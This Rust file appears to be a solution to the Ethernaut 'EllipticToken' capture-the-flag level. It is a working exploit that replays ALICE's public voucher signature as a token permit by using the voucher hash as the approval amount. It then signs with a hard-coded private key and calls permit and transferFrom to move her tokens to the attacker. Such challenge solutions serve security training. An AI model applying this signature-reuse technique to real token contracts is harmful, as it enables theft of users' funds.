//! Ethernaut 35 — EllipticToken.
//!
//! Goal: ALICE must hold no tokens.
//!
//! https://github.com/ethernaut/blob/d05643a/contracts/src/levels/EllipticToken.sol

use alloy::{
    primitives::{Address, U256, address, hex, keccak256},
    signers::{SignerSync, local::PrivateKeySigner},
    sol_types::SolValue,
};
use async_trait::async_trait;
use ctf::ethereum::ethernaut::lvl35_elliptic_token::*;
use ctf::{Actor, to_ether};

const ALICE: Address = address!("A11CE84AcB91Ac59B0A4E2945C9157eF3Ab17D4e");
/// The public voucher from the level's factory.
const ALICE_VOUCHER_SIGNATURE: &str = "ab1dcd2a2a1c697715a62eb6522b7999d04aa952ffa2619988737ee675d9494f2b50ecce40040bcb29b5a8ca1da875968085f22b7c0a50f29a4851396251de121c";

pub struct Exploit;

#[async_trait]
impl ctf::Exploit for Exploit {
    type Target = Target;

    async fn attack(
        self,
        target: &Self::Target,
        offender: &Actor,
    ) -> eyre::Result<()> {
        let provider = offender.provider();
        let token = EllipticToken::new(target.address, provider.clone());

        // `permit` verifies the owner's signature against `bytes32(amount)`
        // itself, so the amount can be the voucher hash ALICE already
        // signed, and her public voucher signature approves a spender.
        let voucher_hash = keccak256(
            (
                to_ether(10),
                ALICE,
                keccak256(
                    "BOB and ALICE are part of the secret sauce".as_bytes(),
                ),
            )
                .abi_encode_packed(),
        );
        let amount = U256::from_be_bytes(voucher_hash.0);
        let owner_signature = hex::decode(ALICE_VOUCHER_SIGNATURE)?;
        let spender: PrivateKeySigner =
            "0x2a871d0798f97d79848a013d4936a73bf4cc922c825d33c1cf7073dff6d409c6"
                .parse()?;
        let accept_hash =
            keccak256((ALICE, offender.address(), amount).abi_encode_packed());
        let spender_signature =
            spender.sign_hash_sync(&accept_hash)?.as_bytes().to_vec();

        token
            .permit(
                amount,
                offender.address(),
                owner_signature.into(),
                spender_signature.into(),
            )
            .from(offender.address())
            .send()
            .await?
            .watch()
            .await?;
        token
            .transferFrom(ALICE, offender.address(), to_ether(10))
            .from(offender.address())
            .send()
            .await?
            .watch()
            .await?;
        Ok(())
    }
}
